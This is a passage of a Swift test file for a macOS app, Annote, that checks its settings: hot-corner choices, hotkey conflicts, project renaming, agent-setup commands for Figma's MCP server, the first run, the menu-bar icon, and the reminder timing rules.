import AppKit
import Foundation
import SwiftUI
import AnnoteCore
@testable import AnnoteApp

// To merge into Sources/AnnoteChecks: copy this file, add `@testable import AnnoteApp` is already here, and call
// `await settingsChecks { name, ok, detail in check(name, ok, detail) }` next to `modelChecks`. It uses Rig from Fakes.swift.

@MainActor final class FakeRecorder: HotkeyRecording {
    var starts = 0, stops = 0, listening = false
    private var onKey: ((Hotkey) -> Void)?, onCancel: (() -> Void)?
    func start(onKey: @escaping (Hotkey) -> Void, onCancel: @escaping () -> Void) { starts += 1; listening = true; self.onKey = onKey; self.onCancel = onCancel }
    func stop() { stops += 1; listening = false; onKey = nil; onCancel = nil }
    /// The real recorder ends its own recording before it calls back, so this does the same.
    func press(_ h: Hotkey) { let k = onKey; listening = false; onKey = nil; onCancel = nil; k?(h) }
    func esc() { let c = onCancel; listening = false; onKey = nil; onCancel = nil; c?() }
}
@MainActor final class FakeMonitor: CornerMonitoring { var corner: Corner?; var onFire: () -> Void = {} }

let K = Hotkey(keyCode: 40, modifiers: Hotkey.control | Hotkey.option, key: "K")
let J = Hotkey(keyCode: 38, modifiers: Hotkey.control | Hotkey.option, key: "J")

@MainActor func settingsChecks(_ report: @escaping (String, Bool, String) -> Void) async {
    func check(_ name: String, _ ok: @autoclosure () -> Bool, _ detail: @autoclosure () -> String = "") { report(name, ok(), detail()) }

    // ---------- hot corner rows (PRD 5.1: the list comes from macOS, a taken corner is disabled and never hidden) ----------
    do {
        let free = SettingsLogic.cornerChoices(HotCornerRule.all([:]))
        check("all four corners listed, in order", free.map(\.corner) == [.tl, .tr, .bl, .br])
        check("with nothing set in macOS every corner is enabled", free.allSatisfy(\.enabled) && free.map(\.label) == ["Top left", "Top right", "Bottom left", "Bottom right"], "\(free)")
        let some = SettingsLogic.cornerChoices(HotCornerRule.all([.bl: 2, .br: 14, .tl: 1, .tr: 0]))
        check("a taken corner stays in the list", some.count == 4)
        check("a taken corner is disabled", some.map(\.enabled) == [true, true, false, false], "\(some.map(\.enabled))")
        check("a taken corner names the macOS action with the shared words", some[2].label == "Bottom left: \(Words.cornerTakenRow("Mission Control"))" && some[3].label == "Bottom right: Quick Note in macOS", some[2].label + " / " + some[3].label)
        check("0 and 1 count as free (assumed rule, from HotCornerRule)", some[0].enabled && some[1].enabled)
        let unknown = SettingsLogic.cornerChoices(HotCornerRule.all([.tl: 99]))
        check("an unknown macOS action counts as taken", !unknown[0].enabled && unknown[0].label.hasSuffix("in macOS"), unknown[0].label)
        let all = SettingsLogic.cornerChoices(HotCornerRule.all([.tl: 2, .tr: 3, .bl: 4, .br: 5]))
        check("all four taken: all disabled, none hidden", all.count == 4 && all.allSatisfy { !$0.enabled })
        let none = SettingsLogic.cornerChoices([])
        check("before the first read nothing is offered as free", none.count == 4 && none.allSatisfy { !$0.enabled })
        // The real pop-up, filled by the same function the window uses
        let b = NSPopUpButton(frame: .zero, pullsDown: false)
        CornerPopUp.fill(b, choices: some, selection: .tl)
        let rows = b.menu?.items.map { ($0.title, $0.isEnabled) } ?? []
        check("pop-up: Off then four corners", rows.map(\.0) == ["Off", "Top left", "Top right", "Bottom left: Mission Control in macOS", "Bottom right: Quick Note in macOS"], "\(rows)")
        check("pop-up: Off and the free corners are enabled, the taken ones are DISABLED", rows.map(\.1) == [true, true, true, false, false], "\(rows.map(\.1))")
        check("pop-up: the selection is the model's corner", b.titleOfSelectedItem == "Top left")
        CornerPopUp.fill(b, choices: some, selection: nil)
        check("pop-up: no corner selects Off", b.titleOfSelectedItem == "Off")
        CornerPopUp.fill(b, choices: free, selection: .br)
        check("pop-up: Bottom right selects its row", b.titleOfSelectedItem == "Bottom right" && b.indexOfSelectedItem == 4)
        let coord = CornerPopUp.Coordinator(); var picked: [Corner?] = []
        coord.onSelect = { picked.append($0) }
        b.selectItem(at: 0); coord.picked(b); b.selectItem(at: 3); coord.picked(b)
        check("pop-up: choosing reports Off then the corner", picked == [nil, .bl], "\(picked)")
        check("display labels come from Words, Off last", DisplayStyle.allCases.map(SettingsLogic.displayLabel) == [Words.automatic, Words.notch, Words.island, Words.off])
        check("screen status words", SettingsLogic.screenStatus(allowed: true) == Words.on && SettingsLogic.screenStatus(allowed: false) == Words.off)
        check("VoiceOver hears Control Option Space, not symbols", SettingsLogic.spoken(Hotkey.default.caps) == "Control Option Space", SettingsLogic.spoken(Hotkey.default.caps))
        check("Screen Recording link is the one the brief gives", SettingsLogic.screenRecordingPane?.absoluteString == "x-apple.systempreferences:com.apple.preference.security?Privacy_ScreenCapture")
    }
    // ---------- the text for each hotkey problem ----------
    do {
        let cases: [(String, HotkeyProblem, String)] = [
            ("needs a modifier", .needsModifier, Words.hotkeyNeedsModifier),
            ("macOS uses it", .macOS("Spotlight"), "macOS uses this shortcut for Spotlight. Pick another one."),
            ("another app uses it", .taken, Words.hotkeyTaken),
            ("register failed", .failed(-9878), Words.hotkeyFailed),
        ]
        for (n, p, text) in cases {
            check("problem text: \(n)", p.message == text, p.message)
            // The 12 word floor in Words.errors only holds for a long action name ("the next input source"). With "Spotlight" the message is 9 words.
            check("problem text: \(n) is at most 20 words", Words.count(p.message) <= 20, "\(Words.count(p.message))")
        }
        check("the two retry messages tell the user how to leave", Words.hotkeyTaken.contains("Esc") && Words.hotkeyFailed.contains("Esc"))
    }
    // ---------- the assignable hotkey (the owner's request) ----------
    do {
        let r = Rig(); defer { r.cleanup() }
        let rec = FakeRecorder(), ed = HotkeyEditor(model: r.model, recorder: rec)
        check("shows the default as key caps", r.model.hotkey.caps == ["⌃", "⌥", "Space"])
        check("no Use default while the shortcut is the default", !ed.showsReset)
        check("no message at open", ed.message == nil)
        ed.change()
        check("Change starts recording", ed.recording && rec.listening && rec.starts == 1)
        rec.press(K)
        check("a free combination is assigned and recording ends", !ed.recording && !rec.listening && r.model.hotkey == K && r.keys.current == K)
        check("the caps now show the new shortcut (the island reads the same)", r.model.hotkey.caps == ["⌃", "⌥", "K"])
        check("Use default appears once it differs", ed.showsReset)
        check("it is remembered in UserDefaults", (r.defaults.data(forKey: "hotkey").flatMap { try? JSONDecoder().decode(Hotkey.self, from: $0) }) == K)

        ed.change()
        check("Use default hides while recording", !ed.showsReset)
        rec.press(Hotkey(keyCode: 40, modifiers: 0, key: "K"))
        check("a plain key is refused with its reason", ed.message == Words.hotkeyNeedsModifier && r.model.hotkey == K, "\(String(describing: ed.message))")
        check("a refused try stays in recording and listens again", ed.recording && rec.listening && rec.starts == 3, "starts \(rec.starts)")
        check("the old shortcut stays live", r.keys.current == K)
        r.sys.list = [SystemShortcut(id: 64, keyCode: 38, flags: SystemShortcuts.controlFlag | SystemShortcuts.optionFlag, name: "Spotlight")]
        rec.press(J)
        check("a macOS shortcut is refused and named", ed.message == "macOS uses this shortcut for Spotlight. Pick another one." && ed.recording, "\(String(describing: ed.message))")
        r.sys.list = []; r.keys.refuse = .taken
        rec.press(J)
        check("a combination another app holds is refused", ed.message == Words.hotkeyTaken && ed.recording && r.model.hotkey == K)
        r.keys.refuse = nil
        rec.press(J)
        check("a good combination after a refusal is assigned and clears the message", ed.message == nil && !ed.recording && r.model.hotkey == J && r.keys.current == J)

        ed.change(); rec.press(Hotkey(keyCode: 40, modifiers: 0, key: "K"))
        rec.esc()
        check("Esc cancels, keeps the old shortcut and clears the message", !ed.recording && ed.message == nil && r.model.hotkey == J && r.keys.current == J)
        ed.change(); ed.cancel()
        check("the Cancel button also stops the recorder", !ed.recording && rec.stops >= 1 && !rec.listening)

        r.keys.refuse = .taken
        ed.reset()
        check("Use default that cannot register shows why and keeps the shortcut", ed.message == Words.hotkeyTaken && r.model.hotkey == J)
        r.keys.refuse = nil
        ed.reset()
        check("Use default restores the default and hides itself", r.model.hotkey == .default && ed.message == nil && !ed.showsReset && r.keys.current == .default)
    }
    // A problem the model already holds when Settings opens
    do {
        let r = Rig(); defer { r.cleanup() }
        let keys = FakeHotkeys(); keys.refuse = .taken
        let m = AppModel(vault: Vault(root: r.root), clipboard: r.clip, front: r.front, capture: r.cap, hotkeys: keys, systemShortcuts: r.sys, corners: r.corners, scheduler: r.sched, defaults: r.defaults)
        m.start()
        let ed = HotkeyEditor(model: m, recorder: FakeRecorder())
        check("a problem found at launch is shown when Settings opens", ed.message == Words.hotkeyTaken, "\(String(describing: ed.message))")
        keys.refuse = nil
        ed.change(); (ed.recorder as! FakeRecorder).press(K)
        check("choosing a working shortcut clears it", ed.message == nil && m.hotkeyProblem == nil)
    }
    // macOS takes the saved shortcut later: Settings opening re-reads and shows it
    do {
        let r = Rig(); defer { r.cleanup() }
        let st = SettingsState(model: r.model, recorder: FakeRecorder())
        r.sys.list = [SystemShortcut(id: 61, keyCode: Hotkey.spaceKeyCode, flags: SystemShortcuts.controlFlag | SystemShortcuts.optionFlag, name: "the next input source")]
        check("before Settings opens the model has not noticed", st.editor.message == nil)
        st.opened()
        check("opening Settings re-reads macOS and shows the conflict", st.editor.message == Words.hotkeyMacOS("the next input source"), "\(String(describing: st.editor.message))")
    }
    // ---------- Settings state: project name and corner ----------
    do {
        let r = Rig(); defer { r.cleanup() }
        let st = SettingsState(model: r.model, recorder: FakeRecorder())
        check("the name field starts with the active project", st.projectName == "My project")
        st.projectName = "  Harbor  "; st.commitName()
        check("rename trims and saves", r.model.activeName == "Harbor" && st.projectName == "Harbor", r.model.activeName)
        st.projectName = "   "; st.commitName()
        check("an empty name puts the old one back", r.model.activeName == "Harbor" && st.projectName == "Harbor")
        st.projectName = "Pier"; st.windowLeft()
        check("leaving the window saves what was typed", r.model.activeName == "Pier")

        r.corners.values = [.bl: 2, .br: 14]
        st.opened()
        check("opening reads the corner list from macOS", r.model.cornerStatuses.first { $0.corner == .br }?.macAction == "Quick Note")
        r.model.setCorner(.br)
        check("a taken corner cannot be set, even if the picker sent it", r.model.corner == nil)
        r.model.setCorner(.tl)
        check("a free corner can be set", r.model.corner == .tl)
        r.model.setCorner(nil)
        check("Off turns the corner off", r.model.corner == nil)
        st.model.setDisplay(.island)
        check("display is stored", r.model.display == .island && r.defaults.string(forKey: "display") == "island")
        st.model.setDisplay(.off)
        check("display Off is stored and comes back after a restart", r.model.display == .off && r.defaults.string(forKey: "display") == "off" && Rig(root: r.root, suite: r.suite).model.display == .off)
        for notch in [true, false] {
            check("display Off draws the island as Automatic does, notch \(notch)", IslandPresentation.resolve(display: .off, screenHasNotch: notch) == IslandPresentation.resolve(display: .automatic, screenHasNotch: notch))
            let off = DisplayDemoState.look(style: .off, screenHasNotch: notch), auto = DisplayDemoState.look(style: .automatic, screenHasNotch: notch)
            check("display Off demo rests on the same island as Automatic, notch \(notch)", off == auto)
            check("display Off demo: the pointer rests on the closed island, notch \(notch)", { let p = DisplayDemoState.pointerRest(off); return p.y >= off.topGap && p.y <= off.topGap + off.rest.height && p.x > 0 && p.x < DemoMetrics.width }())
        }
        check("only Off draws the pointer and key caps in the Display demo", DisplayStyle.allCases.filter(DisplayDemoState.hoverOff) == [.off])
        check("display Off demo is about 2.5 seconds or less", DisplayDemoState.offTotal <= 2.6, "\(DisplayDemoState.offTotal)")
        check("display Off has a spoken hint", !Words.displayOffHint.isEmpty && Words.displayOffHint.contains("save shortcut"))
    }
    // ---------- Agent setup (PRD 5.15, reading A) ----------
    do {
        let e = AgentSetup.entries
        check("agent setup: Claude Code, Codex, Cursor, VS Code and Other, in that order", e.map(\.name) == ["Claude Code", "Codex", "Cursor", "VS Code", "Other"], "\(e.map(\.name))")
        // These strings are Figma's own, from developers.figma.com (remote-server-installation, read 2026-12-08). A failing check here
        // means someone edited the list. Compare with Figma's page before changing the expected text.
        check("agent setup: Claude Code is Figma's command", AgentSetup.entry(named: "Claude Code")?.text == "claude mcp add --transport http figma https://mcp.figma.com/mcp")
        check("agent setup: Codex is Figma's command", AgentSetup.entry(named: "Codex")?.text == "codex mcp add figma --url https://mcp.figma.com/mcp")
        check("agent setup: Other is the bare address", AgentSetup.entry(named: "Other")?.text == "https://mcp.figma.com/mcp")
        func json(_ n: String) -> [String: Any]? { AgentSetup.entry(named: n).flatMap { $0.text.data(using: .utf8) }.flatMap { try? JSONSerialization.jsonObject(with: $0) as? [String: Any] } }
        let cursor = (json("Cursor")?["mcpServers"] as? [String: Any])?["figma"] as? [String: Any]
        check("agent setup: Cursor is valid JSON with mcpServers.figma.url", cursor?["url"] as? String == AgentSetup.remoteURL && cursor?.count == 1, "\(String(describing: cursor))")
        let code = (json("VS Code")?["servers"] as? [String: Any])?["figma"] as? [String: Any]
        check("agent setup: VS Code is valid JSON with servers.figma, url and type http", code?["url"] as? String == AgentSetup.remoteURL && code?["type"] as? String == "http" && (json("VS Code")?["inputs"] as? [Any])?.isEmpty == true, "\(String(describing: code))")
        check("agent setup: every entry names only the remote address, never a local one", e.allSatisfy { $0.text.contains(AgentSetup.remoteURL) && !$0.text.contains("127.0.0.1") && !$0.text.contains("localhost") })
        check("agent setup: no entry has leading or trailing blank space to paste", e.allSatisfy { $0.text == $0.text.trimmingCharacters(in: .whitespacesAndNewlines) })
        check("agent setup: an unknown name finds nothing", AgentSetup.entry(named: "Nobody") == nil)

        let r = Rig(); defer { r.cleanup() }
        let st = SettingsState(model: r.model, recorder: FakeRecorder())
        st.copyAgentSetup("Codex")
        check("agent setup: Copy puts that agent's text on the clipboard and nothing else", r.clip.writes == ["codex mcp add figma --url https://mcp.figma.com/mcp"], "\(r.clip.writes)")
        check("agent setup: the island says Copied", r.model.view == .confirm(Words.copied), "\(r.model.view)")
        check("agent setup: Annote never reads the clipboard to do it (AGENTS.md)", r.clip.reads == 0, "\(r.clip.reads)")
        let before = r.clip.writes.count
        st.copyAgentSetup("Nobody")
        check("agent setup: an unknown name writes nothing", r.clip.writes.count == before)
        check("agent setup: the labels pass the banned-word list", [Words.setAgent, Words.copySetup].allSatisfy { Words.everyString.contains($0) })
        check("agent setup: the open menu is a counted state", Words.budgets.contains { $0.strings == AgentSetup.entries.map(\.name) })
    }
    // ---------- first run ----------
    do {
        check("first run: fresh vault", FirstRun.shouldShow(projectNames: ["My project"], itemCount: 0, done: false))
        check("first run: not twice", !FirstRun.shouldShow(projectNames: ["My project"], itemCount: 0, done: true))
        check("first run: not when renamed", !FirstRun.shouldShow(projectNames: ["Harbor"], itemCount: 0, done: false))
        check("first run: not when there are items", !FirstRun.shouldShow(projectNames: ["My project"], itemCount: 3, done: false))
        check("first run: not with two projects", !FirstRun.shouldShow(projectNames: ["My project", "Harbor"], itemCount: 0, done: false))
        let r = Rig(); defer { r.cleanup() }
        check("first run: the real model on a fresh vault", FirstRun.shouldShow(r.model))
        r.defaults.set(true, forKey: FirstRun.doneKey)
        check("first run: the flag stops it", !FirstRun.shouldShow(r.model))
    }
    await firstRunFlowChecks(report)
    // ---------- menu ----------
    do {
        check("menu: the gestures item says Disable while on and Enable while off",
              MenuBar.gesturesTitle(on: true) == "Disable Notch gestures" && MenuBar.gesturesTitle(on: false) == "Enable Notch gestures")
        let icon = MenuBar.icon()
        check("menu: the icon is a template image with a size", icon.isTemplate && icon.size.width == 18)
        // The menu bar mark is the app icon's A and dot (option 6a). Read back from real pixels at 4 times the size.
        let px = 72
        if let rep = NSBitmapImageRep(bitmapDataPlanes: nil, pixelsWide: px, pixelsHigh: px, bitsPerSample: 8, samplesPerPixel: 4, hasAlpha: true, isPlanar: false, colorSpaceName: .deviceRGB, bytesPerRow: 0, bitsPerPixel: 0),
           let ctx = NSGraphicsContext(bitmapImageRep: rep) {
            NSGraphicsContext.saveGraphicsState(); NSGraphicsContext.current = ctx
            icon.draw(in: NSRect(x: 0, y: 0, width: px, height: px)); NSGraphicsContext.restoreGraphicsState()
            func a(_ x: Int, _ y: Int) -> CGFloat { rep.colorAt(x: x, y: y)?.alphaComponent ?? -1 }
            // A point in the SVG's grid (DockIcon.glyphBounds, y down) as a pixel. The glyph takes 86 percent of the width, centred.
            let s = Double(px) * 0.86 / 456
            func at(_ x: Double, _ y: Double) -> CGFloat { a(Int((Double(px) / 2 + (x - 512) * s).rounded()), Int((Double(px) / 2 + (y - 512.5) * s).rounded())) }
            var minX = px, maxX = -1, minY = px, maxY = -1, ink = 0
            for x in 0..<px { for y in 0..<px where a(x, y) > 0.5 { minX = min(minX, x); maxX = max(maxX, x); minY = min(minY, y); maxY = max(maxY, y); ink += 1 } }
            check("menu: the mark is the A: ink in both legs and the dot", at(330, 650) > 0.9 && at(700, 650) > 0.9 && at(480, 612.5) > 0.9, "\(at(330, 650)) \(at(700, 650)) \(at(480, 612.5))")
            check("menu: the A is open between the legs, above and below the dot", at(480, 540) < 0.1 && at(480, 690) < 0.1, "\(at(480, 540)) \(at(480, 690))")
            check("menu: nothing touches the edge of the square", minX > 0 && minY > 0 && maxX < px - 1 && maxY < px - 1, "x \(minX)...\(maxX) y \(minY)...\(maxY)")
            check("menu: the mark is centred", abs((minX + maxX) - (px - 1)) <= 2 && abs((minY + maxY) - (px - 1)) <= 2, "x \(minX)...\(maxX) y \(minY)...\(maxY)")
            check("menu: it is a mark and not a blot (a fifth to half of its own box is ink)", { let box = (maxX - minX + 1) * (maxY - minY + 1); return box > 0 && ink * 5 > box && ink * 2 < box }(), "\(ink) of \((maxX - minX + 1) * (maxY - minY + 1))")
        } else { check("menu: the icon can be read back as pixels", false) }
    }
    // ---------- wiring ----------
    do {
        let r = Rig(); defer { r.cleanup() }
        let mon = FakeMonitor()
        Wiring.wireCorner(r.model, mon)
        check("corner monitor starts off", mon.corner == nil)
        r.model.setCorner(.tl); await r.settle()
        check("the monitor follows the model's corner", mon.corner == .tl)
        r.model.setPaused(true); await r.settle()
        check("a paused app watches no corner", mon.corner == nil)
        r.model.setPaused(false); await r.settle()
        check("resuming watches it again", mon.corner == .tl)
        mon.onFire(); await r.settle()
        check("a fire saves through the model", r.model.items.count == 1, "\(r.model.items.count)")

        // macOS took the corner after we last looked: the fire must not save, and the corner turns off with the sentence
        let r2 = Rig(); defer { r2.cleanup() }
        let mon2 = FakeMonitor()
        Wiring.wireCorner(r2.model, mon2)
        r2.model.setCorner(.br); await r2.settle()
        r2.corners.values = [.br: 2]
        mon2.onFire(); await r2.settle()
        check("a fire after macOS took the corner saves nothing", r2.model.items.isEmpty)
        check("and says so in the island", r2.model.view == .error(.cornerTaken(corner: .br, action: "Mission Control")))
        check("and the monitor stops watching", mon2.corner == nil && r2.model.corner == nil)

        // re-read on becoming active
        let r3 = Rig(); defer { r3.cleanup() }
        let center = NotificationCenter()
        Wiring.refreshWhenNeeded(r3.model, center: center, queue: nil)
        r3.corners.values = [.tl: 4]
        check("before the app becomes active the model has the old list", r3.model.cornerStatuses.first { $0.corner == .tl }?.macAction == nil)
        center.post(name: NSApplication.didBecomeActiveNotification, object: nil)
        check("becoming active re-reads the corners", r3.model.cornerStatuses.first { $0.corner == .tl }?.macAction == "Desktop")
        // re-read when the panel opens
        r3.corners.values = [.tr: 5]
        r3.model.openPanel(); await r3.settle()
        check("opening the panel re-reads the corners", r3.model.cornerStatuses.first { $0.corner == .tr }?.macAction == "Start Screen Saver")
    }
}

// ---------- Reminder (open #5, the owner's request: set it up in Settings, for habit) ----------
// The rules are `Reminder` (pure, so fixed dates decide them), then the model on fake time and a fake scheduler.
// 2026-12-09: no Snooze (owner). Dismiss means "not again today". A gap only counts inside one day (UX review).
@MainActor func reminderChecks(_ report: @escaping (String, Bool, String) -> Void) {
    func check(_ name: String, _ ok: @autoclosure () -> Bool, _ detail: @autoclosure () -> String = "") { report(name, ok(), detail()) }
    // The person's own day: the rules read the Mac's calendar and time zone, so the check builds its dates the same way.
    let cal = Calendar.current
    func at(_ d: Int, _ h: Int, _ m: Int = 0) -> Date { cal.date(from: DateComponents(year: 2026, month: 12, day: d, hour: h, minute: m))! }
    // 2026-12-07 is a Monday, 12-12 a Saturday, 12-13 a Sunday.
    let monday = 7, tuesday = 8, saturday = 12, sunday = 13
    let r60 = Reminder(minutes: 60)
    func due(_ r: Reminder = r60, now: Date, last: Date?, dismissed: Date? = nil, shown: Date? = nil, paused: Bool = false) -> Bool {
        r.due(now: now, lastSave: last, dismissedOn: dismissed, shownAt: shown, paused: paused, calendar: cal)
    }

    check("reminder: off by default", !Reminder().isOn && Reminder().minutes == 0)
    check("reminder: only the offered intervals count, anything else is off", Reminder(minutes: 7).minutes == 0 && Reminder(minutes: -60).minutes == 0 && Reminder(minutes: 1).minutes == 0 && Reminder(minutes: 60).minutes == 60)
    check("reminder: off never fires", !due(Reminder(), now: at(monday, 14), last: at(monday, 9)))
    check("reminder: nothing saved yet means nothing is overdue", !due(now: at(monday, 14), last: nil))
    check("reminder: not before the interval has passed", !due(now: at(monday, 10, 59), last: at(monday, 10)))
    check("reminder: fires at the interval", due(now: at(monday, 11), last: at(monday, 10)))
    check("reminder: paused stops it", !due(now: at(monday, 14), last: at(monday, 10), paused: true))
    check("reminder: not from 18:00", !due(now: at(monday, 18), last: at(monday, 10)))
    check("reminder: fires at 17:59", due(now: at(monday, 17, 59), last: at(monday, 10)))
    check("reminder: never on a Saturday or a Sunday", !due(now: at(saturday, 14), last: at(saturday, 9)) && !due(now: at(sunday, 14), last: at(sunday, 9)))
    // The case the UX review found: a long gap that began on an earlier day.
    check("reminder: it does not greet you the next morning", !due(now: at(tuesday, 9), last: at(monday, 17)))
    check("reminder: ...nor after a weekend", !due(now: at(monday + 7, 9, 30), last: at(monday + 4, 17)))
    check("reminder: ...nor later that same morning, if nothing was saved today", !due(now: at(tuesday, 14), last: at(monday, 17)))
    check("reminder: a first save today starts the wait", due(now: at(tuesday, 11), last: at(tuesday, 10)) && !due(now: at(tuesday, 10, 59), last: at(tuesday, 10)))
    // Dismiss
    check("reminder: Dismiss keeps it quiet for the rest of the day", !due(now: at(monday, 16), last: at(monday, 10), dismissed: at(monday, 11)))
    check("reminder: ...but only that day", due(now: at(tuesday, 11), last: at(tuesday, 10), dismissed: at(monday, 11)))
    // One nudge per interval
    check("reminder: one nudge per interval", !due(now: at(monday, 11, 30), last: at(monday, 10), shown: at(monday, 11)))
    check("reminder: it asks again one interval after it showed", due(now: at(monday, 12), last: at(monday, 10), shown: at(monday, 11)))
    check("reminder: a save after it showed starts a new wait", !due(now: at(monday, 12, 30), last: at(monday, 12), shown: at(monday, 11)))
    check("reminder: minutes since is whole and never negative", Reminder.minutesSince(at(monday, 10), now: at(monday, 11, 59)) == 119 && Reminder.minutesSince(at(monday, 12), now: at(monday, 10)) == 0)
    // The words
    check("reminder: minutes up to 89, then hours", Reminder.ago(minutes: 30) == "30 minutes" && Reminder.ago(minutes: 89) == "89 minutes" && Reminder.ago(minutes: 90) == "2 hours" && Reminder.ago(minutes: 120) == "2 hours" && Reminder.ago(minutes: 479) == "8 hours", "\(Reminder.ago(minutes: 90)) \(Reminder.ago(minutes: 479))")
    check("reminder: one minute is singular", Reminder.ago(minutes: 1) == "1 minute")
    check("reminder: a long gap never reads as thousands of minutes", !Words.reminderLine(3840).contains("3840"), Words.reminderLine(3840))

    // The model, on fake time.
    func saveOne(_ r: Rig, _ when: Date) { try? r.model.vault.add(kind: .note, title: "A", props: Props(), image: nil, note: "n", project: r.model.activeProject, created: when); r.model.reload() }
    do {
        let r = Rig(); defer { r.cleanup() }
        check("reminder: a new install has it off", !r.model.reminder.isOn && r.defaults.integer(forKey: "reminderMinutes") == 0)
        check("reminder: off sets no timer", r.sched.pending["reminder"] == nil)
        r.model.setReminder(minutes: 60)
        check("reminder: Settings turns it on and keeps the choice", r.model.reminder.minutes == 60 && r.defaults.integer(forKey: "reminderMinutes") == 60)
        check("reminder: turning it on starts a one minute timer", r.sched.pending["reminder"]?.0 == 60, "\(String(describing: r.sched.pending["reminder"]?.0))")
        r.model.setReminder(minutes: 0)
        check("reminder: Off stops the timer", r.sched.pending["reminder"] == nil && !r.model.reminder.isOn)
        r.model.setReminder(minutes: 45)
        check("reminder: a choice that is not offered turns it off", !r.model.reminder.isOn && r.sched.pending["reminder"] == nil)
    }
    do {   // It shows, when nothing else is open, and goes away.
        let r = Rig(); defer { r.cleanup() }
        saveOne(r, at(monday, 10))
        r.model.now = { at(monday, 12) }
        r.model.setReminder(minutes: 60)
        r.model.checkReminder()
        check("reminder: the island shows it with the minutes since the last save", r.model.view == .reminder(120), "\(r.model.view)")
        check("reminder: it goes away by itself, as an error does", r.sched.pending["error"]?.0 == NoteRules.errorSeconds)
        r.sched.fire("error")
        check("reminder: ...and the island is collapsed again", r.model.view == .collapsed, "\(r.model.view)")
        r.model.now = { at(monday, 12, 30) }; r.model.checkReminder()
        check("reminder: it does not come straight back", r.model.view == .collapsed)
        r.model.now = { at(monday, 13) }; r.model.checkReminder()
        check("reminder: it comes back one interval later", r.model.view == .reminder(180), "\(r.model.view)")
        r.model.dismissReminder()
        check("reminder: Dismiss closes it", r.model.view == .collapsed)
        r.model.now = { at(monday, 16) }; r.model.checkReminder()
        check("reminder: ...and it stays quiet for the rest of the day", r.model.view == .collapsed, "\(r.model.view)")
        saveOne(r, at(tuesday, 9, 30)); r.model.now = { at(tuesday, 10, 30) }; r.model.checkReminder()
        check("reminder: the next day it can show again", r.model.view == .reminder(60), "\(r.model.view)")
    }
    do {
        let r = Rig(); defer { r.cleanup() }
        saveOne(r, at(monday, 10)); r.model.now = { at(monday, 12) }; r.model.setReminder(minutes: 60)
        r.model.setPaused(true); r.model.checkReminder()
        check("reminder: Pause stops it", r.model.view == .collapsed)
    }
    do {
        let r = Rig(); defer { r.cleanup() }
        saveOne(r, at(monday, 17)); r.model.now = { at(tuesday, 9, 5) }; r.model.setReminder(minutes: 30)
        r.model.checkReminder()
        check("reminder: first thing next morning it stays quiet", r.model.view == .collapsed, "\(r.model.view)")
    }
    do {   // It never interrupts.
        for busy in [IslandView.card, .panel, .selecting] {
            let r = Rig(); defer { r.cleanup() }
            saveOne(r, at(monday, 10)); r.model.now = { at(monday, 14) }; r.model.setReminder(minutes: 60)
            r.model.show(busy); r.model.checkReminder()
            check("reminder: it never replaces \(busy)", r.model.view == busy, "\(r.model.view)")
        }
        let r = Rig(); defer { r.cleanup() }
        saveOne(r, at(monday, 10)); r.model.now = { at(monday, 14) }; r.model.setReminder(minutes: 60)
        r.model.show(.error(.screenOff)); r.model.checkReminder()
        check("reminder: it never replaces an error", r.model.view == .error(.screenOff), "\(r.model.view)")
        r.model.show(.collapsed); r.model.show(.peek); r.model.checkReminder()
        check("reminder: it does not cover the hover state either", r.model.view == .peek, "\(r.model.view)")
    }
    do {   // A choice made in an earlier launch is honoured, and its timer starts.
        let r = Rig(); defer { r.cleanup() }
        r.defaults.set(120, forKey: "reminderMinutes")
        let again = Rig(root: r.root, suite: r.suite); defer { again.cleanup() }
        check("reminder: the choice survives a relaunch", again.model.reminder.minutes == 120)
        check("reminder: ...and the timer starts on launch", again.sched.pending["reminder"]?.0 == 60)
    }
    // ---------- the settings flow (owner, 2026-12-09): hours, weekends, a sample ----------
    check("reminder: the defaults are weekdays, 09:00 to 18:00", r60.startHour == 9 && r60.endHour == 18 && !r60.weekends)
    check("reminder: a pair of hours that is out of range or empty falls back as a pair", [(18, 9), (12, 12), (-1, 5), (30, 40), (9, 25), (24, 24), (0, 0), (5, -3)].allSatisfy {
        let r = Reminder(minutes: 60, startHour: $0.0, endHour: $0.1); return r.startHour == 9 && r.endHour == 18 }, "\(Reminder(minutes: 60, startHour: 18, endHour: 9))")
    check("reminder: any hour of the day is allowed, from 00:00 to 24:00", { let r = Reminder(minutes: 60, startHour: 0, endHour: 24); return r.startHour == 0 && r.endHour == 24 }() && Reminder(minutes: 60, startHour: 23, endHour: 24).startHour == 23 && Reminder(minutes: 60, startHour: 0, endHour: 1).endHour == 1 && Reminder(minutes: 60, startHour: 3, endHour: 5).startHour == 3)
    let allDay = Reminder(minutes: 60, startHour: 0, endHour: 24), night = Reminder(minutes: 60, startHour: 1, endHour: 5)
    check("reminder: a window to 24:00 includes the last hour of the day", due(allDay, now: at(monday, 23, 59), last: at(monday, 22)) && !due(Reminder(minutes: 60, startHour: 9, endHour: 23), now: at(monday, 23, 30), last: at(monday, 21)))
    check("reminder: a window from 00:00 includes the first hour of the day", due(allDay, now: at(monday, 1, 30), last: at(monday, 0, 15)))
    check("reminder: ...and still waits the interval inside it", !due(allDay, now: at(monday, 0, 45), last: at(monday, 0, 0)))
    check("reminder: an early morning window works", due(night, now: at(monday, 3, 30), last: at(monday, 2)) && !due(night, now: at(monday, 5), last: at(monday, 3)) && !due(night, now: at(monday, 0, 40), last: at(monday, 0, 0)))
    check("reminder: a wait never carries over midnight", !due(allDay, now: at(tuesday, 0, 30), last: at(monday, 23, 0)) && !due(allDay, now: at(tuesday, 8), last: at(monday, 23, 30)))
    check("reminder: every hour of the day is in or out, as chosen", (0..<24).allSatisfy { h in
        let day = Reminder(minutes: 60, startHour: 9, endHour: 18); let inside = (9..<18).contains(h)
        return day.inHours(at(monday, h, 30), calendar: cal) == inside && allDay.inHours(at(monday, h, 30), calendar: cal) }, "\((0..<24).filter { !allDay.inHours(at(monday, $0, 30), calendar: cal) })")
    let early = Reminder(minutes: 60, startHour: 8, endHour: 20)
    check("reminder: a later end hour is honoured", !due(now: at(monday, 19, 30), last: at(monday, 17)) && due(early, now: at(monday, 19, 30), last: at(monday, 17)))
    check("reminder: ...and an earlier start hour", !due(now: at(monday, 8, 30), last: at(monday, 7)) && due(early, now: at(monday, 8, 30), last: at(monday, 7)))
    check("reminder: a shorter window still stops at its end", !due(Reminder(minutes: 60, startHour: 10, endHour: 12), now: at(monday, 12), last: at(monday, 10, 30)) && due(Reminder(minutes: 60, startHour: 10, endHour: 12), now: at(monday, 11, 45), last: at(monday, 10, 30)))
    let wk = Reminder(minutes: 60, weekends: true)
